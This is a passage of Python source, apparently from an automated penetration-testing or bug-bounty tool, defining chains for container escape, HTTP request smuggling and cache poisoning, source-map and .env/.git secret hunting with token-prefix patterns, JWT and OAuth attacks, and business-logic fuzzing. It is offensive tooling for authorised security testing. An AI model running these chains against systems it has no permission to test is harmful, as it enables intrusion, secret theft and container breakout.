                        "detail": f"Mixed status codes in parallel flood: {sorted(unique)}",
                    })

        if tool_id == "race.timing_probe" and ctx.get("flood_responses"):
            # State detection step — check for post-flood inconsistencies
            if "duplicate" in lower or "negative" in lower or "inconsistent" in lower:
                findings.append({
                    "source": "race_state_detect",
                    "type": "state_inconsistency",
                    "severity": "high",
                    "target": ctx.get("target", ""),
                    "detail": "Post-flood state check detected inconsistency",
                })
        return findings

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        if result.findings:
            return ["exploit"]
        return []


# ---------------------------------------------------------------------------
# ContainerEscapeChain — detect env → check caps → check socket → check privmode → escape
# ---------------------------------------------------------------------------

class ContainerEscapeChain(BaseChain):
    """
    Container escape detection and exploitation chain.

    1. Detect container environment (/.dockerenv, /proc/1/cgroup).
    2. Check capabilities (capsh --print) for dangerous caps like
       SYS_ADMIN, SYS_PTRACE, DAC_READ_SEARCH.
    3. Check for Docker socket mount (/var/run/docker.sock).
    4. Check for privileged mode (seccomp disabled, all caps).
    5. Attempt known escape vectors (cgroup notify_on_release, mount
       host filesystem, Docker socket API abuse).

    All steps are sequential because later steps depend on information
    from earlier detection phases.
    """

    CHAIN_NAME = "container_escape"

    # Dangerous Linux capabilities that enable container escape
    _DANGEROUS_CAPS = [
        "cap_sys_admin", "cap_sys_ptrace", "cap_dac_read_search",
        "cap_sys_module", "cap_sys_rawio", "cap_sys_chroot",
        "cap_net_admin", "cap_net_raw",
    ]

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "detect_container",
                "tool_id": "container.escape_check",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "checks": [
                        "file_exists:/.dockerenv",
                        "file_exists:/run/.containerenv",
                        "file_read:/proc/1/cgroup",
                        "file_read:/proc/self/mountinfo",
                        "env:container",
                        "env:KUBERNETES_SERVICE_HOST",
                    ],
                },
            },
            {
                "name": "check_capabilities",
                "tool_id": "container.escape_check",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "checks": [
                        "capsh_print",
                        "cat:/proc/self/status",
                        "cat:/proc/1/status",
                    ],
                    "parse_caps": True,
                },
            },
            {
                "name": "check_docker_socket",
                "tool_id": "container.sock_abuse",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "socket_paths": [
                        "/var/run/docker.sock",
                        "/run/docker.sock",
                        "/var/run/containerd/containerd.sock",
                        "/run/containerd/containerd.sock",
                        "/var/run/crio/crio.sock",
                    ],
                    "probe_only": True,
                },
            },
            {
                "name": "check_privileged",
                "tool_id": "container.escape_check",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "checks": [
                        "seccomp:/proc/self/status",
                        "devices:/dev",
                        "sysfs:/sys/kernel",
                        "all_caps_check",
                    ],
                    "dangerous_caps": self._DANGEROUS_CAPS,
                    "known_caps": ctx.get("container_caps", []),
                },
            },
            {
                "name": "attempt_escape",
                "tool_id": "container.escape_check",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "escape_vectors": self._select_vectors(ctx),
                    "docker_socket": ctx.get("docker_socket_path", ""),
                    "is_privileged": ctx.get("is_privileged", False),
                    "caps": ctx.get("container_caps", []),
                    "dry_run": ctx.get("escape_dry_run", False),
                },
            },
        ]

    @staticmethod
    def _select_vectors(ctx: Dict[str, Any]) -> List[str]:
        """Choose escape vectors based on what earlier steps discovered."""
        vectors = []
        caps = [c.lower() for c in ctx.get("container_caps", [])]
        if ctx.get("docker_socket_path"):
            vectors.append("docker_socket_api")
        if ctx.get("is_privileged"):
            vectors.append("cgroup_notify_on_release")
            vectors.append("mount_host_filesystem")
        if "cap_sys_admin" in caps:
            vectors.append("cgroup_notify_on_release")
            vectors.append("mount_host_filesystem")
        if "cap_sys_ptrace" in caps:
            vectors.append("process_injection")
        if "cap_dac_read_search" in caps:
            vectors.append("shocker_open_by_handle")
        if "cap_sys_module" in caps:
            vectors.append("kernel_module_load")
        if "cap_net_admin" in caps:
            vectors.append("arp_spoof_host")
        # Always try these low-risk checks
        if not vectors:
            vectors.append("proc_environ_read")
            vectors.append("mount_info_leak")
        return vectors

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        if tool_id == "container.escape_check":
            step_name = ""
            for step in ctx.get("_current_steps", []):
                pass
            lower = stdout.lower()

            # Detection step
            if "/.dockerenv" in stdout or "docker" in lower or "containerd" in lower:
                result: Dict[str, Any] = {"is_container": True}
                if "kubernetes" in lower:
                    result["container_runtime"] = "kubernetes"
                elif "docker" in lower:
                    result["container_runtime"] = "docker"
                else:
                    result["container_runtime"] = "unknown"

                # Parse capabilities
                caps = []
                for cap in self._DANGEROUS_CAPS:
                    if cap in lower:
                        caps.append(cap)
                if caps:
                    result["container_caps"] = caps

                # Privileged mode detection
                if (
                    "seccomp" in lower and "0" in stdout
                    or "privileged" in lower
                    or len(caps) >= 5
                ):
                    result["is_privileged"] = True

                return result
            return {}
        if tool_id == "container.sock_abuse":
            for path in [
                "/var/run/docker.sock", "/run/docker.sock",
                "/var/run/containerd/containerd.sock",
            ]:
                if path in stdout:
                    return {"docker_socket_path": path}
            return {}
        return {}

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        findings = []
        lower = stdout.lower()

        if tool_id == "container.sock_abuse" and ctx.get("docker_socket_path"):
            findings.append({
                "source": "container_escape",
                "type": "docker_socket_exposed",
                "severity": "critical",
                "target": ctx.get("target", ""),
                "detail": f"Docker socket mounted at {ctx['docker_socket_path']}",
            })

        if tool_id == "container.escape_check":
            # Privileged mode finding
            if ctx.get("is_privileged"):
                findings.append({
                    "source": "container_escape",
                    "type": "privileged_container",
                    "severity": "critical",
                    "target": ctx.get("target", ""),
                    "detail": "Container running in privileged mode",
                    "caps": ctx.get("container_caps", []),
                })

            # Dangerous capabilities
            dangerous_found = [
                c for c in ctx.get("container_caps", [])
                if c.lower() in ("cap_sys_admin", "cap_sys_ptrace", "cap_sys_module")
            ]
            if dangerous_found and not ctx.get("is_privileged"):
                findings.append({
                    "source": "container_escape",
                    "type": "dangerous_capabilities",
                    "severity": "high",
                    "target": ctx.get("target", ""),
                    "detail": f"Dangerous capabilities granted: {dangerous_found}",
                })

            # Successful escape attempt
            escape_signals = [
                "escape successful", "host filesystem", "host access",
                "root on host", "breakout confirmed",
            ]
            for signal in escape_signals:
                if signal in lower:
                    findings.append({
                        "source": "container_escape",
                        "type": "container_breakout",
                        "severity": "critical",
                        "target": ctx.get("target", ""),
                        "detail": f"Container escape confirmed: {signal}",
                    })
                    break

        return findings

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        if result.findings:
            return ["cloud_privesc", "recon"]
        return []


# ---------------------------------------------------------------------------
# SmuggleChain — HTTP Request Smuggling (CL.TE / TE.CL / H2.TE)
# ---------------------------------------------------------------------------

class SmuggleChain(BaseChain):
    """
    HTTP Request Smuggling detection and exploitation chain.

    The #1 highest-paying single-vuln class in bug bounty. Detects proxy
    desync between front-end (CDN/reverse proxy) and back-end servers by
    exploiting disagreement on request boundary parsing.

    Pipeline:
      1. proxy_detect    — fingerprint the proxy stack (Server, Via, X-Powered-By)
      2. clte_probe      — Content-Length vs Transfer-Encoding desync
      3. tecl_probe      — Transfer-Encoding vs Content-Length (reverse)
      4. h2te_probe      — HTTP/2 downgrade smuggling
      5. poison_confirm  — inject a smuggled request and verify it poisons
                           the next legitimate request (definitive proof)

    Uses httpx raw request capability. Each step has clear success signals:
    a different response for smuggled vs normal requests, or a poisoned
    response on a clean follow-up request.
    """

    CHAIN_NAME = "smuggle"

    # Timeout and desync detection thresholds
    _PROBE_TIMEOUT_S = 15
    _DESYNC_TIMEOUT_DELTA_S = 5  # if response is >5s slower, possible desync

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "proxy_detect",
                "tool_id": "enum.httpx",
                "params_fn": lambda ctx: {
                    "targets": ctx["target"],
                    "follow_redirects": False,
                    "title": False,
                    "tech_detect": True,
                    "status_code": True,
                    "headers": True,
                },
            },
            {
                "name": "clte_probe",
                "tool_id": "smuggle.clte",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "proxy_info": ctx.get("proxy_info", {}),
                    "timeout": self._PROBE_TIMEOUT_S,
                },
            },
            {
                "name": "tecl_probe",
                "tool_id": "smuggle.tecl",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "proxy_info": ctx.get("proxy_info", {}),
                    "timeout": self._PROBE_TIMEOUT_S,
                },
            },
            {
                "name": "h2te_probe",
                "tool_id": "smuggle.h2",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "proxy_info": ctx.get("proxy_info", {}),
                    "timeout": self._PROBE_TIMEOUT_S,
                },
            },
            {
                "name": "poison_confirm",
                "tool_id": "smuggle.poison_confirm",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "desync_type": ctx.get("desync_type", ""),
                    "smuggle_payload": ctx.get("smuggle_payload", ""),
                    "timeout": self._PROBE_TIMEOUT_S,
                },
            },
        ]

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        if tool_id == "enum.httpx":
            proxy_info: Dict[str, str] = {}
            for line in stdout.splitlines():
                low = line.lower()
                for hdr in ("server:", "via:", "x-powered-by:", "x-cache:",
                            "x-served-by:", "x-backend:", "x-varnish:"):
                    if hdr in low:
                        key = hdr.rstrip(":")
                        proxy_info[key] = line.split(":", 1)[-1].strip()
            return {"proxy_info": proxy_info}
        if tool_id in ("smuggle.clte", "smuggle.tecl", "smuggle.h2"):
            # If a probe succeeded, record the desync type for poison confirmation
            if "DESYNC" in stdout.upper() or "SMUGGLE" in stdout.upper():
                desync_map = {
                    "smuggle.clte": "CL.TE",
                    "smuggle.tecl": "TE.CL",
                    "smuggle.h2":   "H2.TE",
                }
                return {
                    "desync_type": desync_map.get(tool_id, "unknown"),
                    "smuggle_payload": stdout[:2048],
                }
            return {}
        return {}

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        findings = []
        if tool_id == "smuggle.poison_confirm":
            poison_signals = [
                "poisoned", "smuggled response", "desync confirmed",
                "different response", "injected header",
            ]
            for sig in poison_signals:
                if sig.lower() in stdout.lower():
                    findings.append({
                        "source": "smuggle_chain",
                        "type": "http_request_smuggling",
                        "severity": "critical",
                        "desync_type": ctx.get("desync_type", "unknown"),
                        "target": ctx.get("target", ""),
                        "detail": f"HTTP request smuggling ({ctx.get('desync_type', 'unknown')}) "
                                  f"confirmed via poison test",
                        "raw": stdout[:500],
                    })
                    break
        # Also flag desync detection from probe steps as high findings
        if tool_id in ("smuggle.clte", "smuggle.tecl", "smuggle.h2"):
            if "DESYNC" in stdout.upper():
                desync_map = {
                    "smuggle.clte": "CL.TE",
                    "smuggle.tecl": "TE.CL",
                    "smuggle.h2":   "H2.TE",
                }
                findings.append({
                    "source": "smuggle_chain",
                    "type": "http_request_smuggling",
                    "severity": "high",
                    "desync_type": desync_map.get(tool_id, "unknown"),
                    "target": ctx.get("target", ""),
                    "detail": f"Proxy desync detected ({desync_map.get(tool_id, 'unknown')})",
                    "raw": stdout[:500],
                })
        return findings

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        if result.findings:
            return ["exploit"]  # chain into cache poisoning, auth bypass
        return []


# ---------------------------------------------------------------------------
# SourceMapChain — Source Map + Build Artifact Hunter
# ---------------------------------------------------------------------------

class SourceMapChain(BaseChain):
    """
    Source map and build artifact discovery chain.

    JavaScript source maps expose original source code, internal API routes,
    hardcoded keys, and internal hostnames. Build artifacts like .git, .env,
    and debug endpoints leak sensitive configuration.

    Pipeline:
      1. js_discovery       — find JavaScript files via crawl / known paths
      2. sourcemap_probe    — probe *.js.map, /static/js/*.map, common paths
      3. sourcemap_parse    — download and extract original source paths + secrets
      4. artifact_probe     — .git/HEAD, .git/config, .env, /debug, /actuator
      5. webpack_chunk_hunt — extract webpack chunk names and probe each for maps

    Each step feeds discoveries into the next for maximum coverage.
    """

    CHAIN_NAME = "source_maps"

    # Common source map and build artifact paths to probe
    _SOURCEMAP_PATHS = [
        "/main.js.map", "/bundle.js.map", "/app.js.map", "/vendor.js.map",
        "/static/js/main.js.map", "/static/js/bundle.js.map",
        "/static/js/app.js.map", "/static/js/vendor.js.map",
        "/assets/js/main.js.map", "/assets/js/app.js.map",
        "/dist/main.js.map", "/dist/bundle.js.map",
        "/build/static/js/main.js.map",
        "/js/app.js.map", "/js/chunk-vendors.js.map",
    ]

    _ARTIFACT_PATHS = [
        "/.git/HEAD", "/.git/config", "/.git/index",
        "/.env", "/.env.local", "/.env.production", "/.env.development",
        "/debug", "/debug/vars", "/debug/pprof/",
        "/actuator", "/actuator/env", "/actuator/health", "/actuator/configprops",
        "/.well-known/security.txt", "/.well-known/openid-configuration",
        "/server-status", "/server-info",
        "/.svn/entries", "/.svn/wc.db",
        "/.DS_Store", "/Thumbs.db",
        "/crossdomain.xml", "/clientaccesspolicy.xml",
        "/wp-config.php.bak", "/web.config", "/config.yml",
        "/.npmrc", "/.dockerenv", "/Dockerfile",
        "/package.json", "/composer.json",
    ]

    # Patterns indicating secrets in source map content
    _SECRET_PATTERNS = [
        "apiKey", "api_key", "API_KEY", "secret", "SECRET",
        "password", "PASSWORD", "token", "TOKEN",
        "aws_access_key", "AWS_SECRET", "PRIVATE_KEY",
        "client_secret", "CLIENT_SECRET",
        "database_url", "DATABASE_URL", "DB_PASSWORD",
        "STRIPE_", "TWILIO_", "SENDGRID_", "MAILGUN_",
        "BEGIN RSA PRIVATE", "BEGIN EC PRIVATE", "BEGIN PRIVATE KEY",
        "ghp_", "gho_", "glpat-", "sk-", "pk_live_", "pk_test_",
        "xoxb-", "xoxp-", "xapp-",
    ]

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "js_discovery",
                "tool_id": "enum.httpx",
                "params_fn": lambda ctx: {
                    "targets": ctx["target"],
                    "follow_redirects": True,
                    "status_code": True,
                    "content_type": True,
                    "paths": ["/"],
                },
            },
            {
                "name": "sourcemap_probe",
                "tool_id": "recon.source_maps",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "paths": self._SOURCEMAP_PATHS + [
                        f"{js}.map" for js in ctx.get("js_files", [])
                    ],
                    "timeout": 10,
                },
            },
            {
                "name": "sourcemap_parse",
                "tool_id": "recon.source_maps",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "sourcemap_urls": ctx.get("found_sourcemaps", []),
                    "parse": True,
                    "extract_secrets": True,
                    "secret_patterns": self._SECRET_PATTERNS,
                },
            },
            {
                "name": "artifact_probe",
                "tool_id": "recon.source_maps",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "paths": self._ARTIFACT_PATHS,
                    "timeout": 8,
                },
            },
            {
                "name": "webpack_chunk_hunt",
                "tool_id": "recon.source_maps",
                "params_fn": lambda ctx: {
                    "target": ctx["target"],
                    "chunk_names": ctx.get("webpack_chunks", []),
                    "parse": True,
                    "extract_secrets": True,
                },
            },
        ]

    def _build_context_out(self, tool_id: str, stdout: str, ctx: Dict) -> Dict:
        out: Dict[str, Any] = {}

        if "js_discovery" in str(ctx.get("_current_step", "")):
            # Extract JS file paths from HTML/responses
            js_files = []
            import re
            for match in re.finditer(r'(?:src|href)=["\']([^"\']*\.js(?:\?[^"\']*)?)["\']', stdout):
                js_files.append(match.group(1))
            # Also look for webpack chunk references
            for match in re.finditer(r'["\']([a-zA-Z0-9._-]+\.chunk\.js)["\']', stdout):
                js_files.append(match.group(1))
            out["js_files"] = list(set(js_files))

        # Track found source maps
        if "sourcemap_probe" in str(ctx.get("_current_step", "")):
            found = []
            for line in stdout.splitlines():
                stripped = line.strip()
                if stripped.startswith("http") and ".map" in stripped:
                    found.append(stripped)
                elif "200" in line and ".map" in line:
                    # httpx-style: url [200]
                    parts = line.strip().split()
                    if parts:
                        found.append(parts[0])
            out["found_sourcemaps"] = found

        # Extract webpack chunk names from parsed source maps
        if "sourcemap_parse" in str(ctx.get("_current_step", "")):
            import re
            chunks = []
            for match in re.finditer(r'"([a-zA-Z0-9._-]+\.chunk\.js)"', stdout):
                chunks.append(match.group(1))
            for match in re.finditer(r'"sources":\s*\[([^\]]+)\]', stdout):
                sources_str = match.group(1)
                for src_match in re.finditer(r'"([^"]+)"', sources_str):
                    out.setdefault("source_files", []).append(src_match.group(1))
            out["webpack_chunks"] = list(set(chunks))

        return out

    def _extract_findings(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        findings = []

        # Source map exposure
        if "sourcemap_probe" in str(ctx.get("_current_step", "")) or \
           "sourcemap_parse" in str(ctx.get("_current_step", "")):
            if any(sig in stdout for sig in ['"sources"', '"mappings"', "sourceRoot"]):
                findings.append({
                    "source": "sourcemap_chain",
                    "type": "information_disclosure",
                    "severity": "medium",
                    "target": ctx.get("target", ""),
                    "detail": "JavaScript source maps exposed — original source code accessible",
                    "sourcemaps": ctx.get("found_sourcemaps", []),
                })

        # Secret exposure in source maps
        for pattern in self._SECRET_PATTERNS:
            if pattern in stdout:
                findings.append({
                    "source": "sourcemap_chain",
                    "type": "secret_exposure",
                    "severity": "high",
                    "target": ctx.get("target", ""),
                    "detail": f"Potential secret found in source map: pattern '{pattern}' detected",
                })
                break  # one finding for all secrets, avoid spam

        # Build artifact exposure
        artifact_signals = {
            "ref: refs/heads/": (".git/HEAD exposed", "high"),
            "[core]": (".git/config exposed", "high"),
            "DIRC": (".git/index exposed", "high"),
            "DB_": (".env file exposed", "critical"),
            "API_KEY=": (".env file exposed with API keys", "critical"),
            "SECRET_KEY=": (".env file exposed with secrets", "critical"),
            '"status":"UP"': ("Spring Actuator exposed", "medium"),
            "debug/vars": ("Debug endpoint exposed", "medium"),
            "pprof": ("pprof debug endpoint exposed", "medium"),
        }
        for signal, (detail, severity) in artifact_signals.items():
            if signal in stdout:
                findings.append({
                    "source": "sourcemap_chain",
                    "type": "information_disclosure",
                    "severity": severity,
                    "target": ctx.get("target", ""),
                    "detail": detail,
                })

        return findings

    def _extract_discoveries(self, tool_id: str, stdout: str, ctx: Dict) -> List[Dict]:
        disc = []
        # Extract internal API routes from source maps
        import re
        for match in re.finditer(r'["\']/(api/[a-zA-Z0-9/_-]+)["\']', stdout):
            disc.append({
                "type": "api_route",
                "path": "/" + match.group(1),
                "source": "sourcemap",
            })
        # Extract internal hostnames
        for match in re.finditer(
            r'["\']https?://([a-zA-Z0-9._-]+\.(?:internal|local|corp|priv)[a-zA-Z0-9._-]*)["\']',
            stdout,
        ):
            disc.append({
                "type": "internal_hostname",
                "hostname": match.group(1),
                "source": "sourcemap",
            })
        return disc

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        chains = []
        if result.discoveries:
            chains.append("enum")  # enumerate discovered API routes
        if result.findings:
            chains.append("exploit")
        return chains


# ---------------------------------------------------------------------------
# BehavioralFuzzChain — workflow + boundary + price + rate-limit + mass-assign
# ---------------------------------------------------------------------------

class BehavioralFuzzChain(BaseChain):
    """
    Business-logic fuzzing chain.  Runs after enumeration when an endpoint
    inventory is available.  Delegates to BehavioralFuzzer for each probe
    class, wrapping results as ChainResult findings.

    Steps (sequential — each builds on the endpoint context):
      1. workflow_order — detect and break multi-step flows
      2. param_boundary — boundary values on discovered parameters
      3. price_manipulation — e-commerce field tampering
      4. rate_limit — test rate-limit existence / bypass
      5. mass_assignment — inject privileged fields in POST/PUT
    """

    CHAIN_NAME = "behavioral_fuzz"

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "workflow_order",
                "tool_id": "fuzz.workflow",
                "params_fn": lambda ctx: {"endpoints": ctx.get("discovered_endpoints", [ctx["target"]])},
            },
            {
                "name": "param_boundary",
                "tool_id": "fuzz.boundary",
                "params_fn": lambda ctx: {"endpoint": ctx["target"]},
            },
            {
                "name": "price_manipulation",
                "tool_id": "fuzz.price",
                "params_fn": lambda ctx: {"endpoint": ctx["target"]},
            },
            {
                "name": "rate_limit",
                "tool_id": "fuzz.rate_limit",
                "params_fn": lambda ctx: {"endpoint": ctx["target"]},
            },
            {
                "name": "mass_assignment",
                "tool_id": "fuzz.mass_assign",
                "params_fn": lambda ctx: {"endpoint": ctx["target"]},
            },
        ]

    async def run(self, target: str, initial_context: Optional[Dict[str, Any]] = None) -> ChainResult:
        """Override run to use BehavioralFuzzer directly instead of tool executor."""
        from .behavioral_fuzzer import BehavioralFuzzer, BEHAVIORAL_FUZZ_ENABLED

        result = ChainResult(
            chain_name=self.CHAIN_NAME,
            target=target,
            status=ChainStatus.RUNNING,
        )
        ctx = dict(initial_context or {})
        ctx["target"] = target
        t0 = time.monotonic()

        if not BEHAVIORAL_FUZZ_ENABLED:
            result.status = ChainStatus.COMPLETED
            result.total_duration_s = time.monotonic() - t0
            return result

        try:
            headers = ctx.get("auth_headers", {})
            cookies = ctx.get("auth_cookies", {})
            fuzzer = BehavioralFuzzer(
                base_url=target,
                headers=headers,
                cookies=cookies,
                scope_enforcer=ctx.get("scope_enforcer"),
            )

            endpoints = ctx.get("discovered_endpoints", [target])

            fuzz_methods = [
                ("workflow_order", "fuzz.workflow", fuzzer.fuzz_workflow_order(endpoints)),
                ("param_boundary", "fuzz.boundary", fuzzer.fuzz_parameter_boundaries(target)),
                ("price_manipulation", "fuzz.price", fuzzer.fuzz_price_manipulation(target)),
                ("rate_limit", "fuzz.rate_limit", fuzzer.fuzz_rate_limiting(target)),
                ("mass_assignment", "fuzz.mass_assign", fuzzer.fuzz_mass_assignment(target)),
            ]

            for step_name, tool_id, coro in fuzz_methods:
                step_t0 = time.monotonic()
                try:
                    anomalies = await coro
                    findings = [
                        {
                            "source": f"behavioral_fuzzer.{step_name}",
                            "type": a.test_type,
                            "severity": a.severity,
                            "endpoint": a.endpoint,
                            "expected": a.expected,
                            "actual": a.actual,
                            "evidence": a.evidence,
                        }
                        for a in anomalies
                    ]
                    sr = StepResult(
                        step_name=step_name,
                        tool_id=tool_id,
                        success=True,
                        duration_s=time.monotonic() - step_t0,
                        stdout=f"Found {len(anomalies)} anomalies",
                        findings=findings,
                    )
                except Exception as exc:
                    logger.warning("[behavioral_fuzz] step %s error: %s", step_name, exc)
                    sr = StepResult(
                        step_name=step_name,
                        tool_id=tool_id,
                        success=False,
                        duration_s=time.monotonic() - step_t0,
                        error=str(exc)[:512],
                    )
                result.merge_step(sr)

            failed = sum(1 for s in result.steps if not s.success)
            result.status = (
                ChainStatus.COMPLETED if failed == 0
                else ChainStatus.PARTIAL if result.findings
                else ChainStatus.FAILED
            )
            result.suggested_chains = self._suggest_follow_ons(result)
        except Exception as exc:
            logger.error("[behavioral_fuzz] chain error: %s", exc, exc_info=True)
            result.status = ChainStatus.FAILED
        finally:
            result.total_duration_s = time.monotonic() - t0

        return result

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        chains = []
        for f in result.findings:
            if f.get("type") == "mass_assignment":
                chains.append("exploit")
            if f.get("type") == "rate_limit":
                chains.append("race_condition")
            if f.get("type") == "workflow_order":
                chains.append("auth_confusion")
        return list(set(chains)) or ["exploit"]


# ---------------------------------------------------------------------------
# AuthConfusionChain — token-reuse + jwt-attacks + oauth + session + escalation
# ---------------------------------------------------------------------------

async def _empty_coro() -> list:
    """Return an empty list — used when preconditions for a test are not met."""
    return []


class AuthConfusionChain(BaseChain):
    """
    Authentication state confusion chain.  Runs after auth endpoints are
    discovered.  Delegates to AuthConfusionTester for each probe class.

    Steps (sequential):
      1. token_reuse — horizontal privilege escalation
      2. jwt_attacks — none alg, key confusion, missing claims
      3. oauth_flows — redirect_uri manipulation, state bypass, scope escalation
      4. session_fixation — pre-set session IDs
      5. role_escalation — user token on admin endpoints
      6. expired_tokens — expired / revoked token acceptance
      7. token_confusion — cross-version token acceptance
    """

    CHAIN_NAME = "auth_confusion"

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "token_reuse",
                "tool_id": "auth.token_reuse",
                "params_fn": lambda ctx: {
                    "endpoints": ctx.get("discovered_endpoints", [ctx["target"]]),
                    "tokens": ctx.get("user_tokens", {}),
                },
            },
            {
                "name": "jwt_attacks",
                "tool_id": "auth.jwt_attack",
                "params_fn": lambda ctx: {
                    "token": ctx.get("jwt_token", ""),
                    "endpoints": ctx.get("discovered_endpoints", [ctx["target"]]),
                },
            },
            {
                "name": "oauth_flows",
                "tool_id": "auth.oauth_abuse",
                "params_fn": lambda ctx: {
                    "auth_url": ctx.get("oauth_auth_url", ctx["target"]),
                },
            },
            {
                "name": "session_fixation",
                "tool_id": "auth.session_fixation",
                "params_fn": lambda ctx: {
                    "auth_endpoint": ctx.get("auth_endpoint", ctx["target"]),
                },
            },
            {
                "name": "role_escalation",
                "tool_id": "auth.role_escalation",
                "params_fn": lambda ctx: {
                    "endpoints": ctx.get("discovered_endpoints", [ctx["target"]]),
                    "user_token": ctx.get("user_token", ""),
                    "admin_endpoints": ctx.get("admin_endpoints", []),
                },
            },
            {
                "name": "expired_tokens",
                "tool_id": "auth.expired_token",
                "params_fn": lambda ctx: {
                    "endpoints": ctx.get("discovered_endpoints", [ctx["target"]]),
                },
            },
            {
                "name": "token_confusion",
                "tool_id": "auth.token_confusion",
                "params_fn": lambda ctx: {
                    "endpoints": ctx.get("discovered_endpoints", [ctx["target"]]),
                },
            },
        ]

    async def run(self, target: str, initial_context: Optional[Dict[str, Any]] = None) -> ChainResult:
        """Override run to use AuthConfusionTester directly."""
        from .auth_confusion import AuthConfusionTester, AUTH_CONFUSION_ENABLED

        result = ChainResult(
            chain_name=self.CHAIN_NAME,
            target=target,
            status=ChainStatus.RUNNING,
        )
        ctx = dict(initial_context or {})
        ctx["target"] = target
        t0 = time.monotonic()

        if not AUTH_CONFUSION_ENABLED:
            result.status = ChainStatus.COMPLETED
            result.total_duration_s = time.monotonic() - t0
            return result

        try:
            headers = ctx.get("auth_headers", {})
            cookies = ctx.get("auth_cookies", {})
            tester = AuthConfusionTester(
                base_url=target,
                headers=headers,
                cookies=cookies,
                scope_enforcer=ctx.get("scope_enforcer"),
            )

            endpoints = ctx.get("discovered_endpoints", [target])
            jwt_token = ctx.get("jwt_token", "")
            user_tokens = ctx.get("user_tokens", {})
            user_token = ctx.get("user_token", "")
            admin_endpoints = ctx.get("admin_endpoints", [])
            auth_endpoint = ctx.get("auth_endpoint", target)
            oauth_auth_url = ctx.get("oauth_auth_url", target)

            test_methods = [
                ("token_reuse", "auth.token_reuse",
                 tester.test_token_reuse(endpoints, user_tokens) if len(user_tokens) >= 2 else _empty_coro()),
                ("jwt_attacks", "auth.jwt_attack",
                 tester.test_jwt_attacks(jwt_token, endpoints) if jwt_token else _empty_coro()),
                ("oauth_flows", "auth.oauth_abuse",
                 tester.test_oauth_flows(oauth_auth_url)),
                ("session_fixation", "auth.session_fixation",
                 tester.test_session_fixation(auth_endpoint)),
                ("role_escalation", "auth.role_escalation",
                 tester.test_role_escalation(endpoints, user_token, admin_endpoints)
                 if user_token and admin_endpoints else _empty_coro()),
                ("expired_tokens", "auth.expired_token",
                 tester.test_expired_tokens(endpoints)),
                ("token_confusion", "auth.token_confusion",
                 tester.test_token_confusion(endpoints, user_tokens or None)),
            ]

            for step_name, tool_id, coro in test_methods:
                step_t0 = time.monotonic()
                try:
                    anomalies = await coro
                    findings = [
                        {
                            "source": f"auth_confusion.{step_name}",
                            "type": a.test_type,
                            "severity": a.severity,
                            "endpoint": a.endpoint,
                            "expected": a.expected,
                            "actual": a.actual,
                            "evidence": a.evidence,
                        }
                        for a in anomalies
                    ]
                    sr = StepResult(
                        step_name=step_name,
                        tool_id=tool_id,
                        success=True,
                        duration_s=time.monotonic() - step_t0,
                        stdout=f"Found {len(anomalies)} anomalies",
                        findings=findings,
                    )
                except Exception as exc:
                    logger.warning("[auth_confusion] step %s error: %s", step_name, exc)
                    sr = StepResult(
                        step_name=step_name,
                        tool_id=tool_id,
                        success=False,
                        duration_s=time.monotonic() - step_t0,
                        error=str(exc)[:512],
                    )
                result.merge_step(sr)

            failed = sum(1 for s in result.steps if not s.success)
            result.status = (
                ChainStatus.COMPLETED if failed == 0
                else ChainStatus.PARTIAL if result.findings
                else ChainStatus.FAILED
            )
            result.suggested_chains = self._suggest_follow_ons(result)
        except Exception as exc:
            logger.error("[auth_confusion] chain error: %s", exc, exc_info=True)
            result.status = ChainStatus.FAILED
        finally:
            result.total_duration_s = time.monotonic() - t0

        return result

    def _suggest_follow_ons(self, result: ChainResult) -> List[str]:
        chains = []
        for f in result.findings:
            if f.get("severity") in ("critical", "high"):
                chains.append("exploit")
            if f.get("type") == "jwt_attack":
                chains.append("bypass")
        return list(set(chains)) or []


# ---------------------------------------------------------------------------
# CachePoisonChain — detect_cache → detect_cdn → enumerate_unkeyed → poison_attempt
# ---------------------------------------------------------------------------

class CachePoisonChain(BaseChain):
    """
    Web cache poisoning test chain.  Uses CachePoisoner to detect caching,
    identify the CDN, enumerate unkeyed headers, and attempt cache poisoning.

    Steps (sequential — each feeds context into the next):
      1. detect_cache   — check cache indicators (Age, X-Cache, timing)
      2. detect_cdn     — identify CDN from response headers
      3. enumerate_unkeyed — test headers with canary values for reflection
      4. poison_attempt — send poisoned request then verify cached response
    """

    CHAIN_NAME = "cache_poison"

    def _build_steps(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": "detect_cache",
                "tool_id": "cache.detect",
                "params_fn": lambda ctx: {"url": ctx["target"]},
            },
            {
                "name": "detect_cdn",
                "tool_id": "cache.detect_cdn",
                "params_fn": lambda ctx: {"url": ctx["target"]},
            },
            {
                "name": "enumerate_unkeyed",
                "tool_id": "cache.unkeyed_headers",
                "params_fn": lambda ctx: {"url": ctx["target"]},
            },
            {
                "name": "poison_attempt",
                "tool_id": "cache.poison_probe",
